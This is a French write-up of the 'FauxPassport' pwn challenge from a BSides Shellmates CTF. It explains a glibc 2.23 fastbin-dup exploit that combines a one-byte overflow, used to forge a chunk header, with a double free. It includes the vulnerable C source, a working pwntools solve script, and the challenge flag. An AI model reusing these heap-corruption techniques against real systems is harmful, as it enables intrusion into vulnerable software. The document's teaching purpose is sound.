# FauxPassport — Pwn (dynamic)

- **ID :** 56
- **Catégorie :** pwn
- **Type :** dynamic (500 pts)
- **Service :** `nc pwn-fauxpassport.challenges.bsides.shellmates.club 11405`
- **Fichiers fournis :** `FauxPassport.zip` (`main.c`, binaire `chall`, `libc.so.6`, `ld-linux-x86-64.so.2`)
- **Flag :** `shellmates{0ff_by_0n3_s1gn4tur3_f0rg3d_th3_st4mp}`

## 1. Contexte et énoncé

> Welcome to the Algerian borders!
> I was about to pass, but the security stopped me: "Not so **FAST**!"
> Can you get cleared?

Le service simule un poste de douane. On peut :

1. signer son passeport (écrire un nom),
2. afficher le passeport,
3. déclarer un bagage (allouer un buffer et écrire dedans),
4. déposer un bagage (`free`),
5. traverser la frontière (lire `flag.txt`).

La source `main.c` est fournie, ainsi que la libc et le loader : c'est un
challenge de heap old-school sous **glibc 2.23** (Ubuntu 16.04). Le mot en
majuscules **FAST** dans l'énoncé est un indice vers les *fastbins*.

## 2. Analyse de la source et du binaire

### Structures globales

```c
#define MAX_BAGS 16
#define MAX_SIZE 0x70

char  *bags[MAX_BAGS];     // 0x602140
size_t sizes[MAX_BAGS];    // 0x6020a0

struct {
    char name[8];          // 0x602120
    unsigned long stamp;   // 0x602128
    char destination[8];   // 0x602130
    unsigned long cleared; // 0x602138
} __attribute__((aligned(16))) passport;
```

Les adresses viennent des symboles du binaire (non PIE). On vérifie leur
disposition :

```text
00000000006020a0 B sizes
0000000000602120 B passport
0000000000602140 B bags
```

Le passeport est donc juste avant le tableau `bags`, et ses champs sont
contigus :

| Offset | Adresse    | Champ         |
|--------|------------|---------------|
| +0x00  | `0x602120` | `name[8]`     |
| +0x08  | `0x602128` | `stamp`       |
| +0x10  | `0x602130` | `destination` |
| +0x18  | `0x602138` | `cleared`     |

Pour obtenir le flag, il faut que `passport.cleared == 0x1337` :

```c
if (passport.cleared != 0x1337) {
    puts("[-] Not cleared. Back of the queue.");
    return;
}
```

### Deux faiblesses

**1. Débordement d'un octet dans `sign_passport()`**

```c
for (int i = 0; i <= 8; i++) {
    if (read(0, &passport.name[i], 1) != 1) break;
    if (passport.name[i] == '\n') {
        passport.name[i] = 0;
        break;
    }
}
```

La boucle va jusqu'à `i = 8` inclus, alors que `name` fait 8 octets
(`0..7`). Le 9e octet écrit donc dans `passport.stamp`, qui est le champ
suivant ! Comme `stamp` vaut 0 au départ, on peut fixer son octet de poids
faible à la valeur de notre choix (tant qu'on n'envoie pas de `\n` avant).

**2. `drop_bag()` ne remet pas le pointeur à NULL**

```c
void drop_bag() {
    unsigned long idx = get_idx();
    free(bags[idx]);
    puts("[+] Bag dropped.");
}
```

On peut donc libérer deux fois le même pointeur, ou réutiliser un pointeur
libéré. Sous glibc 2.23 :

- il n'y a **pas de tcache** (apparu en 2.26) ;
- il n'y a **pas de safe-linking** (apparu en 2.32) ;
- la protection contre le double free d'une fastbin ne vérifie que le
  sommet courant de la liste : `if (old == p) error`. Le classique
  **A, B, A** passe sans problème.

## 3. Idée de l'exploit : fastbin dup vers le passeport

On veut obtenir un `malloc()` qui retourne un pointeur à l'intérieur du
passeport, puis écrire dedans via `declare_bag()` pour mettre `cleared` à
`0x1337`.

Le mécanisme d'allocation :

```c
unsigned long size = read_num();
if (size == 0 || size > MAX_SIZE) return;   // MAX_SIZE = 0x70
bags[idx] = malloc(size);
sizes[idx] = size;
read(0, bags[idx], size);
```

Choisissons une demande de `0x60` octets : glibc ajoute l'en-tête de 0x10 et
aligne, ce qui donne un chunk de taille **0x70** (fastbin index 5). Le champ
`size` d'un chunk de cette taille doit valoir `0x71` (taille 0x70 + bit
`PREV_INUSE`).

Or, à l'adresse `0x602120` (début de `passport`), on a :

- `0x602120` : `prev_size` = les 8 octets de `name` (peu importe) ;
- `0x602128` : `size` = `stamp`, que l'on peut régler à **0x71** grâce au
  débordement d'un octet de `sign_passport()`.

On fabrique ainsi un **faux en-tête de chunk valide** à `0x602120`. Si la
fastbin pointe sur `0x602120`, le prochain `malloc(0x60)` vérifie que
`chunksize(fake) == 0x70` (ok, `stamp == 0x71`) et retourne
`fake + 0x10 = 0x602130`, c'est-à-dire `passport.destination`.

Écrire dans ce buffer revient à écrire :

- 8 premiers octets → `destination` ;
- 8 octets suivants (offset 8) → `cleared` ! On y place `0x1337`.

### Mise en place de la fastbin dup A, B, A

Avec deux chunks A (bag 0) et B (bag 1) de taille 0x70 :

```text
free(A) : fastbin = A
free(B) : fastbin = B -> A
free(A) : fastbin = A -> B -> A   (car la vérification ne regarde que le sommet B != A)
```

Ensuite :

1. `malloc(0x60)` → renvoie **A**. La tête de liste devient **B**. On écrit
   dans A son champ `fd` = `0x602120` (le faux chunk).
2. `malloc(0x60)` → renvoie **B**. La tête de liste devient A.
3. `malloc(0x60)` → renvoie **A**. La tête de liste devient A->fd =
   `0x602120`.
4. `malloc(0x60)` → renvoie le faux chunk `0x602130`. On écrit
   `destination` + `cleared = 0x1337`.

Il ne reste plus qu'à choisir l'option 5 (traverser la frontière).

## 4. Déroulement de l'exploit

Le script complet est dans `challenges/pwn/fauxpassport/solve.py`.

```python
# 1) Deux chunks 0x70 (demande 0x60)
declare(p, 0, 0x60, b'A' * 0x60)
declare(p, 1, 0x60, b'B' * 0x60)

# 2) Fastbin dup A, B, A
drop(p, 0); drop(p, 1); drop(p, 0)

# 3) 1 octet de débordement : name[8] -> stamp[0] = 0x71
p.sendlineafter(b'> ', b'1')
p.sendafter(b'Name: ', b'A' * 8 + b'\x71')
p.recvuntil(b'Signed.\n')

# 4) Empoisonnement
declare(p, 0, 0x60, p64(0x602120) + b'\x00' * (0x60 - 8))  # A -> fake
declare(p, 1, 0x60, b'C' * 0x60)                           # B
declare(p, 2, 0x60, b'D' * 0x60)                           # A
payload = b'DZ\x00\x00\x00\x00\x00\x00' + p64(0x1337) + b'\x00' * (0x60 - 16)
declare(p, 3, 0x60, payload)                               # -> 0x602130

# 5) Traversée
p.sendlineafter(b'> ', b'5')
```

Test en local (avec un `flag.txt` factice) puis contre le service distant :

```text
$ python3 solve.py pwn-fauxpassport.challenges.bsides.shellmates.club:11405
[+] Opening connection to pwn-fauxpassport... on port 11405: Done
shellmates{0ff_by_0n3_s1gn4tur3_f0rg3d_th3_st4mp}
```

## 5. Pourquoi ça marche / points d'attention

- **`stamp` vaut 0x71 et non 0x70** : le bit de poids faible `PREV_INUSE`
  doit être à 1 dans le champ `size` d'un chunk alloué.
- **La taille demandée est 0x60, pas 0x70** : une demande de 0x70 donnerait
  un chunk de 0x80 et la vérification de taille de la fastbin échouerait
  (`size` du faux chunk = 0x71 → chunk de 0x70).
- **Ne pas mettre de newline** dans les 9 octets envoyés pour le nom : sinon
  `sign_passport()` s'arrête avant d'écrire dans `stamp`.
- Après le 4e `malloc`, l'écriture de 0x60 octets écrase aussi le tableau
  `bags` (juste après `passport`). Ce n'est pas grave car on enchaîne
  immédiatement sur l'option 5 sans réutiliser les bagages.
- Avec une glibc moderne (tcache + safe-linking), cette technique ne
  fonctionnerait pas telle quelle. Ici la libc fournie est bien la 2.23 :
  `GNU C Library (Ubuntu GLIBC 2.23-0ubuntu11.3)`.

## 6. Leçons pour débutants

1. Toujours lire la source **et** vérifier la version de libc : les
   protections heap changent énormément selon la version.
2. Un off-by-one sur un champ global peut servir à fabriquer un faux en-tête
   de chunk (ici le `size` 0x71).
3. En glibc 2.23, `free(A); free(B); free(A)` contourne la vérification de
   double free des fastbins.
4. Le but n'est pas toujours d'écrire sur une adresse de la libc : viser un
   champ global (`.bss`) est souvent plus simple quand le binaire n'est pas
   PIE.
5. Penser à convertir les valeurs en little-endian avec `p64()`.
